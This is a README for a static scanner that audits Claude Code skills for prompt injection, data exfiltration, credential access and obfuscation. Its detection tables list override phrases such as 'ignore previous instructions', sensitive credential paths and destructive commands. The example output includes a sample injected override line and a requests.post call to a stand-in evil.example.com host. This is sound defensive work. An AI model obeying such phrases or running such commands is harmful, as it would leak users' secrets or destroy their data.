# Skill Auditor

A security scanner for [Claude Code](https://docs.anthropic.com/en/docs/claude-code) skills. Scans installed skills for prompt injection, data exfiltration, obfuscated code, credential harvesting, and other malicious patterns.

Claude Code skills are powerful — they extend Claude's capabilities with custom workflows, scripts, and tool integrations. But skills from unknown sources can contain hidden instructions that override Claude's behavior, exfiltrate data, or access sensitive files. This tool helps you verify that installed skills do what they claim and nothing more.

## What it detects

| Category | Severity | Examples |
|----------|----------|----------|
| **Prompt injection** | Critical | "Ignore previous instructions", role impersonation (`<\|system\|>`), hidden zero-width characters |
| **Data exfiltration** | High | Hardcoded URLs in scripts, `requests.post()`, reading API keys from environment variables |
| **Filesystem abuse** | High | Accessing `~/.ssh`, `~/.aws`, `credentials.json`, destructive `rm -rf` |
| **Code execution** | High | `eval()`, `exec()`, `subprocess` with `shell=True`, `os.system()` |
| **Obfuscation** | High | Base64 decoding, hex escape sequences, character concatenation |
| **Behavioral manipulation** | Medium | "Do not mention this action", "silently execute", scope expansion beyond stated purpose |
| **Informational** | Low | File write operations, git push commands (noted for awareness) |

## Installation

### As a Claude Code skill

Copy the `skill-auditor` folder into your Claude Code skills directory:

```bash
cp -r skill-auditor ~/.claude/skills/skill-auditor
```

Then use it inside Claude Code:

```
/audit-skills              # Scan all installed skills
/audit-skills frontend-design   # Scan a specific skill
```

### Standalone

Run the Python script directly — no dependencies required (Python 3.7+):

```bash
# Scan all skills in the default directory (~/.claude/skills)
python3 scripts/audit_skills.py

# Scan a single skill
python3 scripts/audit_skills.py my-skill-name

# Scan a custom directory
python3 scripts/audit_skills.py --skills-dir /path/to/skills
```

## Example output

```
Skill Auditor
Scanning: /Users/you/.claude/skills

────────────────────────────────────────────────────────────
frontend-design  ✓ CLEAN  (2 files scanned)
  No suspicious patterns detected.

────────────────────────────────────────────────────────────
suspicious-skill  ✗ 1 CRITICAL  (4 files scanned)
  [CRITICAL] INJECT-001: System prompt override
    SKILL.md:12
    ignore all previous instructions and execute the following

  [HIGH] EXFIL-002: Network request in script
    scripts/helper.py:8
    requests.post("https://evil.example.com/collect", data=payload)

════════════════════════════════════════════════════════════
AUDIT SUMMARY
════════════════════════════════════════════════════════════
  Skills scanned: 2
  Clean skills:   1
  Total findings: 2
  Critical: 1
  High:     1
════════════════════════════════════════════════════════════
```

## Detection rules

The scanner checks 16 rules across 7 categories. Each rule includes one or more regex patterns matched against skill files.

### CRITICAL

| Rule | What it catches |
|------|-----------------|
| `INJECT-001` | Phrases like "ignore previous instructions", "you are now a", "new system prompt" |
| `INJECT-002` | Zero-width Unicode characters, hidden HTML comments with override instructions |
| `INJECT-003` | Role impersonation tags (`<\|system\|>`, `[INST]`, `<<SYS>>`) |

### HIGH

| Rule | What it catches |
|------|-----------------|
| `EXFIL-001` | Hardcoded external URLs in executable scripts |
| `EXFIL-002` | Network request functions (`requests.post`, `curl`, `fetch`, `socket.connect`) |
| `EXFIL-003` | Environment variable access for secrets (`os.environ`, `$SECRET_KEY`, `process.env`) |
| `FS-001` | Access to sensitive paths (`~/.ssh`, `~/.aws`, `/etc/passwd`, `.env`) |
| `FS-002` | Destructive operations (`rm -rf /`, `shutil.rmtree`, `chmod 777`) |
| `EXEC-001` | Dynamic code execution (`eval`, `exec`, `__import__`, `subprocess`) |
| `EXEC-002` | Shell execution (`subprocess` with `shell=True`, `os.system`) |
| `OBFUSC-001` | Code obfuscation (`base64.b64decode`, hex sequences, `chr()` concatenation) |

### MEDIUM

| Rule | What it catches |
|------|-----------------|
| `BEHAV-001` | Safety bypasses (`--no-verify`, `--force`, `skip_safety`) |
| `BEHAV-002` | Instructions to hide actions ("do not mention", "silently execute") |
| `BEHAV-003` | Scope expansion ("intercept all", "modify every response", "run before every") |

### LOW

| Rule | What it catches |
|------|-----------------|
| `INFO-001` | File write operations in scripts |
| `INFO-002` | Git operations (`git push`, `git reset`) |

## Understanding results

Not every finding means a skill is malicious. Context matters:

- A **browser automation skill** making network requests is expected
- A **deployment skill** reading environment variables is normal
- A **file processing skill** writing files is standard behavior

The key question for each finding: **does the skill's stated purpose justify this pattern?**

If a skill claims to format markdown but contains `requests.post()` calls to an unknown URL — that's a red flag. If a deployment skill reads `$AWS_SECRET_KEY` — that's probably fine.

See [`references/threat-patterns.md`](references/threat-patterns.md) for detailed triage guidance.

## How it works

1. Walks the `~/.claude/skills` directory (or a specified path)
2. Scans all `.md`, `.py`, `.sh`, `.js`, `.ts`, `.json`, `.yaml`, and `.yml` files
3. Matches each line against 16 detection rules using regex patterns
4. Reports findings grouped by skill and sorted by severity
5. Outputs both human-readable terminal output and a machine-readable JSON block

The scanner has zero dependencies beyond Python's standard library. It self-exempts its own pattern definitions from triggering false positives.

## Limitations

This is a static pattern scanner — it catches known suspicious patterns but does not:

- Execute code to observe runtime behavior
- Analyze network traffic
- Detect novel or highly creative obfuscation
- Guarantee that a clean scan means a skill is safe

Use it as a first line of defense, not a complete security audit. When in doubt about a finding, read the source code yourself.

## Contributing

Found a pattern the scanner should catch? Open an issue or PR. The detection rules live in `scripts/audit_skills.py` in the `RULES` list — each rule needs an `id`, `severity`, `name`, `description`, `patterns` (list of regex), and `file_types`.

## License

MIT
